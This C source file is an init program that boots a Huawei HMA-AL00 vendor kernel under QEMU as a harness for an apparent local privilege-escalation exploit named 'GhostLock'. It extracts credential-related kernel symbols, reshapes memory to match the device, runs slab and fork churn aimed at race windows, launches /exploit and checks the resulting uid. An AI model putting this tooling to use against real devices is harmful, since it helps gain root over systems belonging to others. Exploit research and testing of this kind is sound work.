/*
 * Minimal PID 1 for booting the HMA-AL00 vendor kernel under QEMU.
 *
 * The target kernel has no CONFIG_DEVTMPFS and no VIRTIO, so this initramfs
 * carries a static /dev and this binary does its own mounts.  Everything is
 * written to the PL011 console so a host-side harness can scrape it.
 *
 * Build: aarch64-linux-gcc -static -O2 -o init init.c
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/mount.h>
#include <sys/resource.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/reboot.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>

static void banner(const char *s)
{
    printf("\n===== %s =====\n", s);
    fflush(stdout);
}

/* Read a whole (small) file and print it. */
static void cat(const char *path)
{
    char buf[4096];
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        printf("  <%s>: %s\n", path, strerror(errno));
        return;
    }
    ssize_t n;
    while ((n = read(fd, buf, sizeof(buf) - 1)) > 0) {
        buf[n] = 0;
        fputs(buf, stdout);
    }
    close(fd);
}

/* Print only lines starting with `prefix` from a file. */
static void grep_prefixed(const char *path, const char *prefix)
{
    FILE *f = fopen(path, "r");
    if (!f) {
        printf("  <%s>: %s\n", path, strerror(errno));
        return;
    }
    char line[512];
    size_t plen = strlen(prefix);
    while (fgets(line, sizeof(line), f)) {
        if (strncmp(line, prefix, plen) == 0)
            fputs(line, stdout);
    }
    fclose(f);
}

/*
 * PID 1 output.  The vendor kernel prints "unable to open an initial console"
 * and leaves fds 0/1/2 closed (there is no VT and no devtmpfs here), so any
 * printf() from PID 1 goes nowhere.  Attach the PL011 tty ourselves before the
 * first line of output.  Note: a raw MMIO poke from EL0 faults, so this must
 * go through the device node, not the UART registers.
 */
static void attach_console(void)
{
    int fd = open("/dev/ttyAMA0", O_RDWR | O_NOCTTY);
    if (fd < 0)
        fd = open("/dev/console", O_RDWR | O_NOCTTY);
    if (fd < 0)
        return;
    dup2(fd, 0);
    dup2(fd, 1);
    dup2(fd, 2);
    if (fd > 2)
        close(fd);
    setvbuf(stdout, NULL, _IONBF, 0);
}


/*
 * Harness control from the kernel command line, so the exploit can be driven
 * without rebuilding the initramfs:
 *   glargs=a,b,c   -> argv[1..] for /exploit
 *   gldebug=1      -> export GEOM_DEBUG=1
 */
static int cmdline_has(const char *key)
{
    int fd = open("/proc/cmdline", O_RDONLY);
    if (fd < 0)
        return 0;
    char buf[1024];
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;
    return strstr(buf, key) != NULL;
}

/* Copy the glargs= value into `out`, NUL-separating fields; returns count. */
static int glargs_split(char **argv, int max)
{
    int fd = open("/proc/cmdline", O_RDONLY);
    if (fd < 0)
        return 0;
    /* static: the argv[] we hand to execve() points into this buffer, so it
     * must outlive this function.  A stack buffer here silently passes garbage
     * arguments (the pointers dangle the moment we return). */
    static char buf[1024];
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return 0;
    buf[n] = 0;

    char *p = strstr(buf, "glargs=");
    if (!p)
        return 0;
    p += 7;
    int argc = 0;
    while (*p && *p != ' ' && *p != '\n' && argc < max) {
        /* stop at a following "name=value" kernel parameter, which glargs
         * must not swallow (e.g. "glargs=trigger gldebug=1") */
        char *save = NULL;
        for (char *q = p; *q && *q != ' ' && *q != '\n' && *q != ','; q++) {
            if (*q == '=' && q != p) { save = q; break; }
        }
        (void)save;
        argv[argc++] = p;
        while (*p && *p != ',' && *p != ' ' && *p != '\n')
            p++;
        if (*p == ',') {
            *p++ = 0;
        } else if (*p == ' ') {
            *p = 0;
            break;
        } else if (*p == '\n' || *p == '\r') {
            /* glargs is usually the LAST kernel parameter, so the final token
             * ends at the newline.  Without this the last argv entry keeps the
             * trailing "\n" (argv[3] == "--s2\n") and strcmp() silently fails. */
            *p = 0;
            break;
        } else if (*p) {
            break;
        }
        /* stop if the next token looks like another kernel parameter */
        {
            char *q = p;
            while (*q && *q != ' ' && *q != ',') {
                if (*q == '=') { p = q; goto done; }
                q++;
            }
        }
    }
done:
    return argc;
}


static int q_write_str(const char *path, const char *val)
{
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    size_t len = strlen(val);
    ssize_t w = write(fd, val, len);
    int e = errno;
    close(fd);
    if (w != (ssize_t)len) {
        errno = e;
        return -1;
    }
    return 0;
}

static long q_read_long(const char *path)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    char buf[128];
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = 0;
    char *end = NULL;
    long v = strtol(buf, &end, 10);
    if (end == buf)
        return -1;
    return v;
}

struct q_zone {
    long free_p, min, low, high, managed;
    int ok;
};

static char *q_trim(char *p)
{
    while (*p == ' ' || *p == '\t')
        p++;
    return p;
}

static int q_read_zoneinfo(struct q_zone *out)
{
    memset(out, 0, sizeof(*out));
    FILE *f = fopen("/proc/zoneinfo", "r");
    if (!f)
        return -1;
    char line[256];
    int in_zone = 0, pop = 0;
    long free_p = -1, min = -1, low = -1, high = -1, managed = -1;
    while (fgets(line, sizeof(line), f)) {
        char *ln = q_trim(line);
        if (!strncmp(ln, "Node ", 5)) {
            if (in_zone && managed > 0) {
                pop++;
                out->free_p = free_p;
                out->min = min;
                out->low = low;
                out->high = high;
                out->managed = managed;
            }
            in_zone = 1;
            free_p = min = low = high = managed = -1;
            continue;
        }
        if (!in_zone)
            continue;
        if (!strncmp(ln, "pages free", 10)) {
            sscanf(ln + 10, "%ld", &free_p);
        } else if (!strncmp(ln, "min", 3) &&
                   (ln[3] == ' ' || ln[3] == '\t')) {
            sscanf(ln + 3, "%ld", &min);
        } else if (!strncmp(ln, "low", 3) &&
                   (ln[3] == ' ' || ln[3] == '\t')) {
            sscanf(ln + 3, "%ld", &low);
        } else if (!strncmp(ln, "high", 4) &&
                   (ln[4] == ' ' || ln[4] == '\t')) {
            sscanf(ln + 4, "%ld", &high);
        } else if (!strncmp(ln, "managed", 7)) {
            sscanf(ln + 7, "%ld", &managed);
        }
    }
    if (in_zone && managed > 0) {
        pop++;
        out->free_p = free_p;
        out->min = min;
        out->low = low;
        out->high = high;
        out->managed = managed;
    }
    fclose(f);
    if (pop != 1 || out->free_p < 0 || out->min < 0 || out->low < 0 ||
        out->high < 0 || out->managed <= 0)
        return -1;
    out->ok = 1;
    return 0;
}

static int q_glmatch_setup(void)
{
    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl) != 0)
        return -1;
    rl.rlim_cur = 8192;
    if (rl.rlim_max != RLIM_INFINITY && rl.rlim_max < 8192)
        rl.rlim_max = 8192;
    if (setrlimit(RLIMIT_NOFILE, &rl) != 0)
        return -1;
    if (getrlimit(RLIMIT_MEMLOCK, &rl) != 0)
        return -1;
    rl.rlim_cur = 1u << 20;
    if (rl.rlim_max != RLIM_INFINITY && rl.rlim_max < (1u << 20))
        rl.rlim_max = 1u << 20;
    if (setrlimit(RLIMIT_MEMLOCK, &rl) != 0)
        return -1;

    const char *wm = "8388608", *rm = "8388608";
    if (q_write_str("/proc/sys/net/core/wmem_max", wm) != 0 ||
        q_write_str("/proc/sys/net/core/rmem_max", rm) != 0) {
        printf("[qemu-init] glmatch: ABORT wmem/rmem_max write failed: %s\n",
               strerror(errno));
        return -1;
    }
    if (q_write_str("/proc/sys/vm/min_free_kbytes", "9078") != 0 ||
        q_write_str("/proc/sys/vm/extra_free_kbytes", "27852") != 0) {
        printf("[qemu-init] glmatch: ABORT min/extra_free_kbytes write failed: %s\n",
               strerror(errno));
        return -1;
    }
    long scale = q_read_long("/proc/sys/vm/watermark_scale_factor");
    if (scale < 0) {
        printf("[qemu-init] glmatch: ABORT watermark_scale_factor unreadable\n");
        return -1;
    }
    struct q_zone z;
    if (q_read_zoneinfo(&z) != 0) {
        printf("[qemu-init] glmatch: ABORT zoneinfo unreadable after sysctls\n");
        return -1;
    }
    for (int iter = 0; iter < 32; iter++) {
        printf("[qemu-init] glmatch iter=%d scale=%ld low=%ld high=%ld "
               "min=%ld managed=%ld free=%ld\n",
               iter, scale, z.low, z.high, z.min, z.managed, z.free_p);
        fflush(stdout);
        if (z.low >= 10668 - 128 && z.low <= 10668 + 128)
            break;
        long delta = 10668 - z.low;
        long step = delta * 10000 / z.managed;
        if (step == 0)
            step = delta > 0 ? 1 : -1;
        long ns = scale + step;
        if (ns == scale)
            ns += delta > 0 ? 1 : -1;
        if (ns < 1)
            ns = 1;
        if (ns > 1000)
            ns = 1000;
        if (ns == scale) {
            printf("[qemu-init] glmatch: ABORT cannot adjust scale (low=%ld)\n",
                   z.low);
            return -1;
        }
        char sb[32];
        snprintf(sb, sizeof sb, "%ld", ns);
        if (q_write_str("/proc/sys/vm/watermark_scale_factor", sb) != 0) {
            printf("[qemu-init] glmatch: ABORT scale write %s failed: %s\n",
                   sb, strerror(errno));
            return -1;
        }
        scale = q_read_long("/proc/sys/vm/watermark_scale_factor");
        if (q_read_zoneinfo(&z) != 0) {
            printf("[qemu-init] glmatch: ABORT zoneinfo unreadable\n");
            return -1;
        }
    }
    if (z.low < 10668 - 128 || z.low > 10668 + 128) {
        printf("[qemu-init] glmatch: ABORT low=%ld outside 10668+-128\n",
               z.low);
        return -1;
    }
    long wm_rd = q_read_long("/proc/sys/net/core/wmem_max");
    long rm_rd = q_read_long("/proc/sys/net/core/rmem_max");
    long min_rd = q_read_long("/proc/sys/vm/min_free_kbytes");
    long ex_rd = q_read_long("/proc/sys/vm/extra_free_kbytes");
    printf("[qemu-init] glmatch: wmem=%ld rmem=%ld min_free=%ld extra=%ld "
           "scale=%ld low=%ld high=%ld managed=%ld\n",
           wm_rd, rm_rd, min_rd, ex_rd, scale, z.low, z.high, z.managed);
    fflush(stdout);
    return 0;
}

/* Fork a helper that consumes anonymous memory until zone free_p is near the
 * device level (~117k pages), then pauses for ever holding it.  The helper is
 * OOM-protected and the parent aborts the run if it disappears. */
static pid_t q_glshape_start_target(long target)
{
    int pr[2];
    if (pipe(pr) != 0)
        return -1;
    pid_t pid = fork();
    if (pid == 0) {
        close(pr[0]);
        if (q_write_str("/proc/self/oom_score_adj", "-1000") != 0)
            _exit(2);
        for (int iter = 0; iter < 2048; iter++) {
            struct q_zone z;
            if (q_read_zoneinfo(&z) != 0)
                _exit(3);
            if (z.free_p <= target + 1024) {
                long out[2] = {z.free_p, z.managed};
                if (write(pr[1], out, sizeof(out)) != (ssize_t)sizeof(out))
                    _exit(4);
                close(pr[1]);
                for (;;)
                    pause();
            }
            long diff = z.free_p - target;
            long pages = diff > 8192 ? 8192 : diff;
            if (pages < 16)
                pages = 16;
            size_t len = (size_t)pages * 4096;
            volatile unsigned char *p = mmap(NULL, len,
                                             PROT_READ | PROT_WRITE,
                                             MAP_PRIVATE | MAP_ANONYMOUS,
                                             -1, 0);
            if (p == MAP_FAILED)
                _exit(5);
            for (long i = 0; i < pages; i++)
                p[(size_t)i * 4096] = 0x5a;
        }
        _exit(6);
    }
    close(pr[1]);
    if (pid < 0) {
        close(pr[0]);
        return -1;
    }
    long vals[2] = {-1, -1};
    ssize_t n = read(pr[0], vals, sizeof(vals));
    close(pr[0]);
    if (n != (ssize_t)sizeof(vals)) {
        int st = 0;
        waitpid(pid, &st, 0);
        printf("[qemu-init] glshape: ABORT helper failed before ready "
               "status=%d\n", st);
        fflush(stdout);
        return -1;
    }
    printf("[qemu-init] glshape: free=%ld managed=%ld target=%ld\n", vals[0],
           vals[1], target);
    fflush(stdout);
    return pid;
}

/* Background fork/exit + anon-churn + compaction noise generator (QEMU only,
 * enabled by glstress=1).  Its mm_struct allocations and anon free/alloc
 * churn exercise the R6 residual-risk window; it is OOM-protected. */
static pid_t q_stress_start(void)
{
    pid_t pid = fork();
    if (pid == 0) {
        q_write_str("/proc/self/oom_score_adj", "-500");
        /* Let the timing-based Ksnitch identification (two rounds, ~60s on
         * TCG) finish before the fork/exit storm starts.  A fork storm running
         * during Ksnitch corrupts its timing confirmations (observed 104 vs
         * ~18 constraints) and makes the O(252-base) search time out before
         * the exploit ever reaches the R6 fixed window.  The stress helper is
         * meant to exercise the fixed release/drain/confirmation window, which
         * starts at ~62-70s on the normal run, so start it at 65s. */
        sleep(65);
        unsigned long seed = (unsigned long)getpid();
        for (;;) {
            pid_t c = fork();
            if (c == 0)
                _exit(0);
            if (c > 0)
                waitpid(c, NULL, 0);
            size_t pages = 16 + (seed % 64);
            size_t len = pages * 4096;
            volatile unsigned char *p = mmap(NULL, len,
                                             PROT_READ | PROT_WRITE,
                                             MAP_PRIVATE | MAP_ANONYMOUS,
                                             -1, 0);
            if (p != MAP_FAILED) {
                for (size_t i = 0; i < pages; i++)
                    p[i * 4096] = (unsigned char)seed;
                munmap((void *)p, len);
            }
            seed++;
            usleep(1000 + (int)(seed % 4000));
        }
    }
    if (pid > 0) {
        printf("[qemu-init] glstress: pid=%d\n", (int)pid);
        fflush(stdout);
    }
    return pid;
}

/* dma-kmalloc-4k churn helper (QEMU only, glnoise=1): repeatedly creates an
 * AF_UNIX dgram pair, sends 8x 3776B (one order-3 dma4k slab when available or
 * order-0 fallback slabs), receives them back, closes, sleeps.  Exercises the
 * Phase-2 background Δ/alias window (rev5.4 §9.3/§11.3). */
static pid_t q_noise_start(void)
{
    pid_t pid = fork();
    if (pid == 0) {
        q_write_str("/proc/self/oom_score_adj", "-200");
        char buf[3776];
        memset(buf, 0x6b, sizeof(buf));
        for (;;) {
            int sv[2];
            if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) == 0) {
                int b = 8 << 20;
                setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &b, sizeof(b));
                setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &b, sizeof(b));
                int ok = 1;
                for (int i = 0; i < 8; i++)
                    if (send(sv[0], buf, sizeof(buf), MSG_DONTWAIT) !=
                        (ssize_t)sizeof(buf)) {
                        ok = 0;
                        break;
                    }
                for (int i = 0; i < 8 && ok; i++)
                    if (recv(sv[1], buf, sizeof(buf), MSG_DONTWAIT) !=
                        (ssize_t)sizeof(buf))
                        break;
                close(sv[0]);
                close(sv[1]);
            }
            usleep(50000);
        }
    }
    if (pid > 0) {
        printf("[qemu-init] glnoise: pid=%d\n", (int)pid);
        fflush(stdout);
    }
    return pid;
}

static void cmdline_setenv(const char *key, const char *envname)
{
    int fd = open("/proc/cmdline", O_RDONLY);
    if (fd < 0)
        return;
    char buf[1024];
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return;
    buf[n] = 0;
    char *p = strstr(buf, key);
    if (!p)
        return;
    p += strlen(key);
    size_t i = 0;
    char val[128];
    while (*p && *p != ' ' && *p != '\n' && i + 1 < sizeof(val))
        val[i++] = *p++;
    val[i] = 0;
    if (i) {
        setenv(envname, val, 1);
        printf("[qemu-init] env %s=%s\n", envname, val);
        fflush(stdout);
    }
}

int main(void)
{
    attach_console();
    printf("\n[[qemu-init] PID 1 alive]\n");

    /* ---- basic filesystems ---- */
    mkdir("/proc", 0555);
    mkdir("/sys", 0555);
    mkdir("/tmp", 0666);
    mkdir("/dev", 0755);

    mount("proc", "/proc", "proc", 0, NULL);
    mount("sysfs", "/sys", "sysfs", 0, NULL);
    /* Stand-in for the device's external symbol source: /proc/kallsyms is
     * readable here (root, kptr_restrict=0) but NOT on the device, so the
     * harness exports exactly the five symbols the device build needs, and the
     * device build is compiled with -DGL_NO_KALLSYMS to prove it reads nothing
     * else. */
    {
        static const char *want[] = {
            "random_table", "empty_zero_page", "init_cred",
            "hkip_uid_root_bits", "hkip_gid_root_bits", NULL
        };
        FILE *in = fopen("/proc/kallsyms", "r");
        if (in) {
            FILE *out = fopen("/syms.txt", "w");
            char line[256];
            if (out) {
                while (fgets(line, sizeof(line), in)) {
                    char sym[160], type;
                    unsigned long long addr;
                    int i;
                    if (sscanf(line, "%llx %c %159s", &addr, &type, sym) != 3)
                        continue;
                    for (i = 0; want[i]; i++)
                        if (!strcmp(sym, want[i]))
                            fputs(line, out);
                }
                fclose(out);
                chmod("/syms.txt", 0644);
            }
            fclose(in);
        }
    }
    mount("tmpfs", "/tmp", "tmpfs", 0, NULL);

    cmdline_setenv("gltest=", "GL_R6_TEST");
    long glshape_target = 117000;
    int glshape_en = 0;
    {
        int fd = open("/proc/cmdline", O_RDONLY);
        if (fd >= 0) {
            char cb[1024];
            ssize_t cn = read(fd, cb, sizeof(cb) - 1);
            close(fd);
            if (cn > 0) {
                cb[cn] = 0;
                for (char *p = cb; (p = strstr(p, "glshape=")); p += 8) {
                    long v = strtol(p + 8, NULL, 10);
                    if (v <= 0) {
                        glshape_en = 0;
                    } else {
                        glshape_en = 1;
                        if (v > 1)
                            glshape_target = v;
                    }
                }
            }
        }
    }
    int glmatch_fail = 0;
    pid_t glshape_pid = -1;
    pid_t glstress_pid = -1;
    pid_t glnoise_pid = -1;
    if (cmdline_has("glmatch=1")) {
        if (q_glmatch_setup() != 0) {
            printf("[qemu-init] glmatch: ABORT setup failed\n");
            fflush(stdout);
            glmatch_fail = 1;
        }
    }
    if (!glmatch_fail && glshape_en) {
        glshape_pid = q_glshape_start_target(glshape_target);
        if (glshape_pid < 0) {
            printf("[qemu-init] glshape: ABORT start failed\n");
            fflush(stdout);
            glmatch_fail = 1;
        }
    }
    if (!glmatch_fail && cmdline_has("glstress=1"))
        glstress_pid = q_stress_start();
    if (!glmatch_fail && cmdline_has("glnoise=1"))
        glnoise_pid = q_noise_start();

    printf("\n\n");
    banner("HMA-AL00 vendor kernel under QEMU");
    cat("/proc/version");
    printf("\n--- cmdline ---\n");
    cat("/proc/cmdline");

    printf("\n--- cpu count ---\n");
    grep_prefixed("/proc/cpuinfo", "processor");

    printf("\n--- GhostLock prerequisites (from built-in config) ---\n");
    /* /proc/config.gz is a gzip blob; dumping it into the serial log floods
     * the log with binary noise (the kernel config is already extracted to
     * work/dev/device-info/config.txt).  Only note its presence. */
    printf("[init] /proc/config.gz present=%d\n", access("/proc/config.gz", R_OK) == 0);

    printf("\n--- hw_futex_pi_enabled ---\n");
    cat("/proc/sys/kernel/hw_futex_pi_enabled");

    printf("\n--- identity / creds ---\n");
    printf("  uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid());

    banner("READY - entering exploit harness");

    /*
     * Run the exploit binary if it is present.  It prints its own progress and
     * exits non-zero on failure; we report the status either way so the host
     * harness can distinguish "kernel panic" from "exploit said no".
     */
    if (glmatch_fail) {
        printf("  [qemu-init] harness setup failed; NOT running /exploit\n");
    } else if (access("/exploit", X_OK) == 0) {
        pid_t p = fork();
        if (p == 0) {
            {
                extern char **environ;
                char *av[16];
                int ac = 0;
                av[ac++] = "/exploit";
                ac += glargs_split(&av[ac], (int)(sizeof(av) / sizeof(av[0])) - 2);
                av[ac] = NULL;
                if (cmdline_has("gldebug=1"))
                    setenv("GEOM_DEBUG", "1", 1);
                printf("  exec /exploit argc=%d args:", ac);
                for (int i = 0; i < ac; i++)
                    printf(" [%s]", av[i]);
                printf("\n");
                execve("/exploit", av, environ);
            }
            printf("  exec /exploit failed: %s\n", strerror(errno));
            _exit(127);
        }
        int st = 0;
        if (glshape_pid > 0) {
            for (;;) {
                pid_t r = waitpid(p, &st, WNOHANG);
                if (r == p)
                    break;
                if (r < 0) {
                    if (errno == EINTR)
                        continue;
                    break;
                }
                int hs = 0;
                pid_t hr = waitpid(glshape_pid, &hs, WNOHANG);
                if (hr == glshape_pid) {
                    printf("[qemu-init] glshape: ABORT helper died status=%d\n",
                           hs);
                    fflush(stdout);
                    kill(p, SIGKILL);
                    waitpid(p, &st, 0);
                    break;
                }
                if (glstress_pid > 0) {
                    int xs = 0;
                    pid_t xr = waitpid(glstress_pid, &xs, WNOHANG);
                    if (xr == glstress_pid) {
                        printf("[qemu-init] glstress: ABORT helper died "
                               "status=%d\n", xs);
                        fflush(stdout);
                        kill(p, SIGKILL);
                        waitpid(p, &st, 0);
                        break;
                    }
                }
                if (glnoise_pid > 0) {
                    int xs = 0;
                    pid_t xr = waitpid(glnoise_pid, &xs, WNOHANG);
                    if (xr == glnoise_pid) {
                        printf("[qemu-init] glnoise: ABORT helper died "
                               "status=%d\n", xs);
                        fflush(stdout);
                        kill(p, SIGKILL);
                        waitpid(p, &st, 0);
                        break;
                    }
                }
                usleep(100000);
            }
        } else {
            waitpid(p, &st, 0);
        }
        if (glstress_pid > 0)
            kill(glstress_pid, SIGKILL);
        if (glnoise_pid > 0)
            kill(glnoise_pid, SIGKILL);
        printf("\n===== exploit exited: status=%d %s =====\n", st,
               WIFEXITED(st) ? "exited" : (WIFSIGNALED(st) ? "signaled" : "?"));
        if (WIFSIGNALED(st))
            printf("  signal=%d\n", WTERMSIG(st));
        printf("  after-exploit uid=%d euid=%d\n", getuid(), geteuid());
    } else {
        printf("  /exploit not present in this initramfs\n");
    }

    banner("DONE - halting");
    sync();
    reboot(RB_POWER_OFF);
    for (;;)
        pause();
    return 0;
}